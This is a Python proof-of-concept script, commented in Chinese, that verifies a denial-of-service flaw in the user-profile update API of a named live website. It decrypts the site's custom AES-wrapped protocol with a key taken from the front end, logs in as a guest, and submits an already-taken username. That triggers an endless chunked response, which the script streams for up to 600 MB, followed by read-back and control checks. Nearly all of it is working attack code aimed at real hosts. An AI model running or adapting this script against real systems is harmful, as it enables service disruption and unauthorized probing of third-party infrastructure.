#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
验证：/p/api/v1/user/info/update 以「已占用 userName + password」触发
      服务端无限重试 chunked 流（1040000 错误体无缝重复，永不结束、无 Content-Length）

  step1 取免费游客 JWT              POST /api/v2/auth/login/guest
  step2 基线（应 userName 空 regUser 0） POST /p/api/v1/user/info
  step3 冲突请求（流式读 N 秒）        POST /p/api/v1/user/info/update
  step4 回读（应仍未落库，必须在对照之前做）  POST /p/api/v1/user/info
  step5 阳性对照（全新名，应单包 code 0） 同 step3 换名（跑在两秒内返回即对照成立）

协议前置（x-yes-2）：
  body = base64(AES-128-ECB(JSON))，Content-Type: application/x-yes-2；
  JSON 必含 siteId/deviceId/毫秒 time；令牌走 sessionId 请求头；H5 UA + Referer。
  AES key 硬编码在前端 bundle，换站必须重新从前端取。

成立判据（缺一不可）：
  step3 响应头 200 且无 content-length；正文是 1040000 的无缝重复；
        读到数百 MB / 数十万次以上、本地截断时连接仍未结束
  step4 回读 userName 仍为空、regUser 仍 0  （冲突这次未落库）
  step5 全新名 <2s 单包 {"code":0}         （排除通用故障；对照会写库，故放最后）

常见失败：1040001=用户名没被占用 | 1050000=siteId 错 |
          1040000 且单包秒回=协议/字段错（不是本条）
"""
import argparse
import base64
import json
import secrets
import sys
import time

import requests
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = b"RZM15kr$Oh=IxG#o"   # AES-128-ECB，前端硬编码；换站重新取
BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")
CHUNK = 64 * 1024


def _pkcs7(b):
    n = BLOCK - len(b) % BLOCK
    return b + bytes([n]) * n


def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    c = Cipher(algorithms.AES(KEY), modes.ECB()).encryptor()
    return base64.b64encode(c.update(_pkcs7(raw)) + c.finalize()).decode()


def dec(b64):
    d = Cipher(algorithms.AES(KEY), modes.ECB()).decryptor()
    raw = d.update(base64.b64decode(b64)) + d.finalize()
    return json.loads(raw[:-raw[-1]].decode())


def dec_maybe(v):
    if isinstance(v, str) and v and len(v) % 4 == 0:
        try:
            return dec(v)
        except Exception:
            return v
    return v


def mk_session(base, token=None):
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-yes-2",
        "platform": "web h5",
        "appVersion": "3.4.0",
        "Origin": base.rstrip("/"),
        "Referer": "https://www.jianhuangweb.vip/",
    })
    if token:
        s.headers["sessionId"] = token
    return s


def body(site_id, device_id, **extra):
    b = {"siteId": site_id, "deviceId": device_id, "time": int(time.time() * 1000)}
    b.update(extra)
    return enc(b)


def guest_login(s, base, site_id, device_id):
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest",
               data=body(site_id, device_id, official_type=1), timeout=20)
    j = r.json()
    print(f"[1 guest ] HTTP {r.status_code} code={j.get('code')} msg={j.get('msg')}")
    d = dec_maybe(j.get("data"))
    tok = d.get("sessionId") if isinstance(d, dict) else None
    if not tok:
        sys.exit("[!] 没拿到 sessionId：查 Content-Type/base64/AES key/siteId/time/deviceId")
    return tok


def info(s, base, site_id, device_id):
    r = s.post(base.rstrip("/") + "/p/api/v1/user/info",
               data=body(site_id, device_id), timeout=20)
    j = r.json()
    d = dec_maybe(j.get("data"))
    d = d if isinstance(d, dict) else {}
    print(f"[   info ] code={j.get('code')} userName={d.get('userName')!r} "
          f"regUser={d.get('regUser')} id={d.get('id')}")
    return j, d


def flood(s, base, site_id, device_id, user, pwd, duration, max_bytes):
    """流式读，统计字节/1040000 次数/耗时；到时限或上限主动断开。"""
    url = base.rstrip("/") + "/p/api/v1/user/info/update"
    t0 = time.time()
    r = s.post(url, data=body(site_id, device_id, userName=user, password=pwd),
               stream=True, timeout=(10, 30))
    print(f"[3 flood ] HTTP {r.status_code} "
          f"content-length={r.headers.get('content-length')!r} "
          f"transfer-encoding={r.headers.get('transfer-encoding')!r} "
          f"server={r.headers.get('server')!r}")
    n = hit = 0
    try:
        for ch in r.iter_content(CHUNK):
            if not ch:
                continue
            n += len(ch)
            hit += ch.count(b'"code":1040000')
            if time.time() - t0 >= duration or n >= max_bytes:
                break
    finally:
        r.close()
    el = time.time() - t0
    print(f"[3 result] {el:.1f}s  bytes={n}  code1040000={hit}  "
          f"rate={n / max(el, .001) / 1048576:.2f} MB/s  "
          f"重复体={b'"code":1040000' in ch if n else False}")
    return n, hit, el


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="API 域名，如 https://n521h5aiv2.yunipinpai.xyz")
    ap.add_argument("--site-id", type=int, default=420022)
    ap.add_argument("--device-id", default=secrets.token_hex(16))
    ap.add_argument("--username", default="admin", help="已占用的用户名")
    ap.add_argument("--password", default="Pw!" + secrets.token_hex(3))
    ap.add_argument("--duration", type=float, default=40, help="流式读取秒数，到点主动断开")
    ap.add_argument("--max-bytes", type=int, default=600 * 1024 * 1024)
    a = ap.parse_args()

    s = mk_session(a.base)
    tok = guest_login(s, a.base, a.site_id, a.device_id)
    s.headers["sessionId"] = tok

    j0, d0 = info(s, a.base, a.site_id, a.device_id)
    if j0.get("code") != 0:
        sys.exit("[!] 基线读不到：token 无效或协议不对")
    if d0.get("userName"):
        print(f"[!] 该会话已是注册态（userName={d0.get('userName')!r}），"
              "建议用 --device-id 现造新游客或换 --base 新会话")

    n, hit, el = flood(s, a.base, a.site_id, a.device_id, a.username, a.password,
                       a.duration, a.max_bytes)
    ok = n > 1024 * 1024 and hit > 1000
    print(f"[判定] 无限流成立={ok}（阈值：>1MB 且 >1000 次 1040000）")
    if not ok:
        print("       若单包秒回 1040000 → 协议/字段错；单包 1040001 → 该名未占用或没带 password")

    # 回读：必须在阳性对照之前，证明冲突这次没落库
    j4, d4 = info(s, a.base, a.site_id, a.device_id)
    if d4.get("regUser") == 0 and not d4.get("userName"):
        print("[4 判定] 冲突请求未落库（userName 空、regUser 0）——成立")
    else:
        print("[4 判定] 回读已变（userName/regUser 非基线），本次可能是改用户名成功路径")

    # 阳性对照：全新名字，应在 ~1s 单包返回（会真的写库，放最后）
    probe = "probe_" + secrets.token_hex(3)
    t1 = time.time()
    r2 = s.post(a.base.rstrip("/") + "/p/api/v1/user/info/update",
                data=body(a.site_id, a.device_id, userName=probe, password=a.password),
                timeout=20)
    print(f"[5 ctrl  ] 新名 {probe} -> {r2.status_code} {r2.text[:120]!r} "
          f"{time.time() - t1:.2f}s")
    print(f"[5 判定] 对照单包返回={r2.headers.get('content-length') is not None}")
    print(f"[提示] 对照名 {probe} 已写入当前游客账号（regUser→1），换取新 deviceId 可重置")


if __name__ == "__main__":
    main()